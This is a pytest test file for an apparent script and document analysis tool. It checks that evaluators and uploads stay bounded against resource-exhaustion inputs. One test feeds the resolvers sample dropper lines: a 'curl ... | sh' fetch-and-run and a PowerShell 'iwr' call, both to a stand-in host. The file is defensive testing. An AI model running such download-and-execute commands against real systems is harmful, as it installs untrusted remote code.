"""Nothing in a script, or in a request, makes the app compute or keep without a bound."""

from __future__ import annotations

import subprocess
from pathlib import Path

import pytest

from docutracex.resolve import arith

BIG = "9**9**9"


def test_arith_values_and_bounds() -> None:
    assert arith.evaluate("(7 + 3) * 2 // 3 ^ 1") == 7
    assert arith.evaluate("1 < 2 and not 3 > 4") is True
    assert arith.evaluate("x == 'a'", {"x": "a"}) is True
    assert arith.evaluate("2 ** 64 - 1") == 2 ** 64 - 1
    for e in (BIG, "1 << 99999999999", "'a' * 99999999999", "(9**2000)**2000"):
        with pytest.raises(OverflowError):
            arith.evaluate(e)
    for e in ("f(1)", "'a'.ljust(9)", "[1, 2]", "y + 1", "lambda: 1", "'%9d' % 1", "1 +", "(" * 500 + ")" * 500):
        with pytest.raises(ValueError):
            arith.evaluate(e)


@pytest.mark.parametrize(("module", "code"), [
    ("sh_eval", f"X=$(({BIG}))\necho $X\n"), ("sh_eval", "X=99999\n" + "((X*=X))\n" * 60),
    ("bat_eval", f"set /a X={BIG}\r\necho %X%\r\n"), ("bat_eval", "set /a X=99999\r\n" + "set /a X*=X\r\n" * 60),
    ("tcl_eval", f"set x [expr {{{BIG}}}]\nputs $x\n"),
    ("js_eval", "var y=99999; for(var i=0;i<60;i++){y=y*y}; var z=9**9**9; eval('a'+y+z)"),
    ("vbs_eval", "y=99999\nFor i=1 To 60\ny=y*y\nNext\nx=9^9^9\n"),
    ("ps_eval", "$y=99999; 1..60 | %{ $y=$y*$y }; $x=[math]::pow(9,999999999)"),
    ("py_eval", "y=99999\nfor i in range(60):\n    y=y*y\n"), ("py_eval", f"x={BIG}\n"),
    ("as_eval", "set x to 99999\nrepeat 60 times\nset x to x * x\nend repeat\n"),
    ("au3_eval", "$y=99999\nFor $i=1 To 60\n$y=$y*$y\nNext\n"),
    ("PHP", "<?php $y=99999; for($i=0;$i<60;$i++){$y=$y*$y;} $x=9**9**9; eval('a');"),
    ("Perl", "my $y=99999; for(1..60){$y=$y*$y;} my $x=9**9**9; eval('a');"),
    ("Ruby", "y=99999\n60.times { y=y*y }\nx=9**9**9\neval('a')\n"),
    ("Lua", "local y=99999 for i=1,60 do y=y*y end local x=9^9^9 load('a')()"),
])
def test_evaluators_stay_bounded(module: str, code: str) -> None:
    """In a process of its own: a regression would hold this one."""
    run = (f"from docutracex.resolve import dyn_eval; dyn_eval.resolver({module!r})({code!r}, 't')" if module[0].isupper()
           else f"from docutracex.resolve import {module}; {module}.resolve({code!r})")
    import sys
    root = Path(__file__).resolve().parent.parent
    subprocess.run([sys.executable, "-c", run], cwd=root, check=True, timeout=30, capture_output=True)


def test_small_arithmetic_is_unchanged() -> None:
    from docutracex.resolve import bat_eval, sh_eval
    s = sh_eval.resolve('A=$((6 * 7))\ncurl "http://files.example/$A" | sh\n')
    assert "files.example/42" in str([vars(x) if hasattr(x, "__dict__") else x for x in s.stages] + s.downloads
                                      if hasattr(s, "downloads") else vars(s))
    b = bat_eval.resolve("@echo off\r\nset /a N=(0x10+010)*2\r\npowershell -c \"iwr http://files.example/%N%\"\r\n")
    assert "files.example/48" in str(vars(b)) + str([str(vars(x)) for x in b.stages if hasattr(x, "__dict__")])


def _portable(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, run) -> list[str]:  # noqa: ANN001
    from docutracex import analyze
    from docutracex.config import settings
    exe = tmp_path / "python"
    exe.write_text("")
    monkeypatch.setattr(settings, "portable_python", lambda: exe)
    monkeypatch.setattr(analyze, "_run_portable", run)
    inside: list[str] = []
    monkeypatch.setattr(analyze, "analyze_case", lambda root: inside.append(str(root)))
    return inside


def test_a_file_past_its_time_is_not_analysed_in_the_web_process(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from docutracex import analyze

    def run(cmd, timeout, listener, env):  # noqa: ANN001, ANN202
        raise subprocess.TimeoutExpired(cmd, 60)
    inside = _portable(monkeypatch, tmp_path, run)
    (tmp_path / "c").mkdir()
    with pytest.raises(RuntimeError, match="time limit"):
        analyze.run_analysis(tmp_path / "c")
    assert not inside


def test_only_a_launch_failure_falls_back(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from docutracex import analyze

    def run(cmd, timeout, listener, env):  # noqa: ANN001, ANN202
        raise PermissionError("not executable")
    inside = _portable(monkeypatch, tmp_path, run)
    (tmp_path / "c").mkdir()
    analyze.run_analysis(tmp_path / "c")
    assert len(inside) == 1


# --- request sizes -----------------------------------------------------------------
@pytest.fixture()
def client(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):  # noqa: ANN201
    from fastapi.testclient import TestClient

    from docutracex.app import create_app
    from docutracex.config import settings
    monkeypatch.setattr(settings, "cases_dir", tmp_path)
    monkeypatch.setenv("DOCUTRACEX_MAX_UPLOAD_MB", "1")
    return TestClient(create_app())


def test_upload_limit(client, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:  # noqa: ANN001
    big, small = b"A" * (1 << 21), b"A" * 1000
    for url, data in (("/api/cases", {}), ("/api/cases/unwrap", {}), ("/api/cases/quick", {"tool": "hex"}),
                      ("/api/yara/upload", {}), ("/api/dynamic/upload", {})):
        r = client.post(url, files={"file": ("factura.bin", big)}, data=data)
        assert r.status_code == 413 and "1 MB" in r.json()["detail"], url
    assert not list(tmp_path.iterdir())
    assert client.post("/api/cases/quick", files={"file": ("factura.bin", small)}, data={"tool": "hex"}).status_code == 201

    def chunks():  # noqa: ANN202  (no declared length)
        head = b'--B\r\nContent-Disposition: form-data; name="file"; filename="f.bin"\r\n\r\n'
        yield head
        for _ in range(40):
            yield b"A" * 65536
        yield b"\r\n--B--\r\n"
    r = client.post("/api/cases", content=chunks(), headers={"Content-Type": "multipart/form-data; boundary=B"})
    assert r.status_code == 413
    monkeypatch.setenv("DOCUTRACEX_MAX_UPLOAD_MB", "0")
    assert client.post("/api/cases/quick", files={"file": ("factura.bin", big)}, data={"tool": "hex"}).status_code == 201
    r = client.post("/api/auth/login", json={"username": "a" * 100_000, "password": "x"})
    assert r.status_code == 413


def test_upload_refused_without_disk_space(client, monkeypatch: pytest.MonkeyPatch) -> None:  # noqa: ANN001
    from docutracex import bodylimit
    monkeypatch.setattr(bodylimit.shutil, "disk_usage", lambda d: type("U", (), {"free": 1000})())
    r = client.post("/api/cases", files={"file": ("factura.bin", b"A")})
    assert r.status_code == 507


def test_rules_archive_is_bounded(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    import io
    import zipfile

    from docutracex import yara_engine
    monkeypatch.setattr(yara_engine, "rules_dir", lambda: tmp_path / "rules")
    monkeypatch.setattr(yara_engine, "MAX_ARCHIVE_RULES", 1000)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("a.yar", "rule a { condition: true }" + " " * 5000)
    with pytest.raises(ValueError, match="more than"):
        yara_engine.add_upload("rules.zip", buf.getvalue())
    assert not list((tmp_path / "rules").iterdir())
